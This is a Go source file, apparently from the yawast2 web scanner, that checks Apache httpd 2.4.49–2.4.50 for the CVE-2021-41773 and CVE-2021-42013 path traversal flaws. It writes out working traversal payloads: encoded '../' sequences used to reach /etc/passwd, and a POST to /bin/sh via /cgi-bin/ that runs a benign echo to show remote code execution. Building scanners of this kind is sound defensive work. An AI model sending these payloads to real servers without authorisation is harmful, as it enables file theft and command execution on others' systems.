package apps

import (
	"context"
	"fmt"
	"math/rand/v2"
	"net/http"
	"net/url"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ApacheTraversal{}) }

const ruleApacheTraversal = "app.apache.cve-2021-41773"

// apacheDotDots are the encodings of ".." that Apache httpd 2.4.49
// (CVE-2021-41773: ".%2e", "%2e%2e") and 2.4.50 (CVE-2021-42013:
// "%%32%65", a double encoding the first fix missed) decode after checking
// for dot segments.
var apacheDotDots = []struct{ dots, cve string }{
	{".%2e", "CVE-2021-41773"},
	{"%%32%65%%32%65", "CVE-2021-42013"},
}

// apacheAliases are aliased directories present in stock configurations:
// the traversal works from an alias, not from the document root.
var apacheAliases = []string{"/cgi-bin/", "/icons/"}

// ApacheTraversal checks Apache httpd 2.4.49 and 2.4.50 for path traversal
// (CVE-2021-41773, CVE-2021-42013), which reads files outside the document
// root and, with mod_cgi, runs programs. Both need the server's root
// directory allowed (not "Require all denied", the default). From the
// stock aliases (/cgi-bin/, /icons/), it sends "../" encoded as each
// release fails to catch:
//
//   - a POST to /bin/sh through /cgi-bin/ whose body echoes the sum of two
//     random numbers, which only a shell prints: the programs run (mod_cgi);
//   - a GET of /etc/passwd: the file is read (without mod_cgi, which would
//     try to run it).
//
// Never a GET of /bin/sh, which would download the binary. Validated on
// 2.4.49, 2.4.50, and 2.4.51 (fixed), with and without mod_cgi and as
// shipped, in test/labs/apache-traversal.
type ApacheTraversal struct{}

func (ApacheTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.apache.traversal",
		Name: "Apache httpd path traversal (CVE-2021-41773, CVE-2021-42013)",
		Description: "Sends encoded \"../\" from the stock aliases: a POST to /bin/sh that echoes a sum (code " +
			"execution through mod_cgi), and a GET of /etc/passwd (file read).",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Server, "apache")},
		Affects:       []engine.Affected{{Product: "apache_httpd", Versions: []string{"2.4.49 - 2.4.50"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "apache", "traversal", "rce"},
		Rules:         []string{ruleApacheTraversal},
	}
}

// traversalPath is prefix, then ".." encoded six times, then file.
func traversalPath(prefix, dots, file string) string {
	return prefix + strings.Repeat(dots+"/", 6) + file
}

// rawRequest builds a request whose path is sent exactly as written.
func rawRequest(ctx context.Context, env *engine.Env, method, rawPath, body string) (*http.Request, error) {
	u := &url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host, Path: "/"}
	req, err := http.NewRequestWithContext(ctx, method, u.String(), strings.NewReader(body))
	if err != nil {
		return nil, err
	}
	// An opaque path starting with "/" is sent as written: Go would
	// otherwise re-encode the "%" of the payload.
	req.URL.Opaque = rawPath
	return req, nil
}

func (ApacheTraversal) Run(ctx context.Context, env *engine.Env) error {
	for _, d := range apacheDotDots {
		if err := ctx.Err(); err != nil {
			return err
		}
		if f := apacheExec(ctx, env, d.dots, d.cve); f != nil {
			env.Emit(*f)
			return nil
		}
		for _, prefix := range apacheAliases {
			if f := apacheRead(ctx, env, prefix, d.dots, d.cve); f != nil {
				env.Emit(*f)
				return nil
			}
		}
	}
	return nil
}

// apacheExec posts a shell script that echoes the sum of two random
// numbers to /bin/sh through /cgi-bin/: the sum appears only if a shell
// ran it (the script itself holds the numbers, not the sum).
func apacheExec(ctx context.Context, env *engine.Env, dots, cve string) *finding.Finding {
	a, b := 1000+rand.IntN(9000), 1000+rand.IntN(9000) //nolint:gosec // a marker, not a secret
	marker := fmt.Sprintf("yw%d", a+b)
	script := fmt.Sprintf("echo Content-Type: text/plain; echo; echo yw$((%d+%d))", a, b)
	path := traversalPath("/cgi-bin/", dots, "bin/sh")
	req, err := rawRequest(ctx, env, http.MethodPost, path, script)
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "text/plain")
	ex, err := env.HTTP.Do(req)
	if err != nil || !strings.Contains(string(ex.Body), marker) {
		return nil
	}
	return apacheFinding(ex, cve, path, script, marker, "code execution",
		"mod_cgi ran /bin/sh, which printed the sum of two random numbers (echo only)")
}

// apacheRead requests /etc/passwd through the alias prefix.
func apacheRead(ctx context.Context, env *engine.Env, prefix, dots, cve string) *finding.Finding {
	path := traversalPath(prefix, dots, "etc/passwd")
	req, err := rawRequest(ctx, env, http.MethodGet, path, "")
	if err != nil {
		return nil
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return nil
	}
	m := passwdLine.Find(ex.Body)
	if m == nil {
		return nil
	}
	return apacheFinding(ex, cve, path, "", string(m), "file read", "/etc/passwd, outside the document root")
}

func apacheFinding(ex *httpx.Exchange, cve, path, payload, highlight, impact, what string) *finding.Finding {
	ev := ex.Evidence()
	ev.Payload = payload
	if payload == "" {
		ev.Payload = path
	}
	ev.Highlight = highlight
	ev.Data = map[string]string{"cve": cve, "impact": impact, "shown": what, "path": path,
		"status": strconv.Itoa(ex.Response.StatusCode)}
	return &finding.Finding{
		RuleID:     ruleApacheTraversal,
		Confidence: finding.ConfidenceCertain,
		// The server, not the path: one finding per site.
		Location: finding.Location{URL: (&url.URL{Scheme: ex.Request.URL.Scheme, Host: ex.Request.URL.Host, Path: "/"}).String(),
			Method: ex.Request.Method},
		Evidence: ev,
	}
}
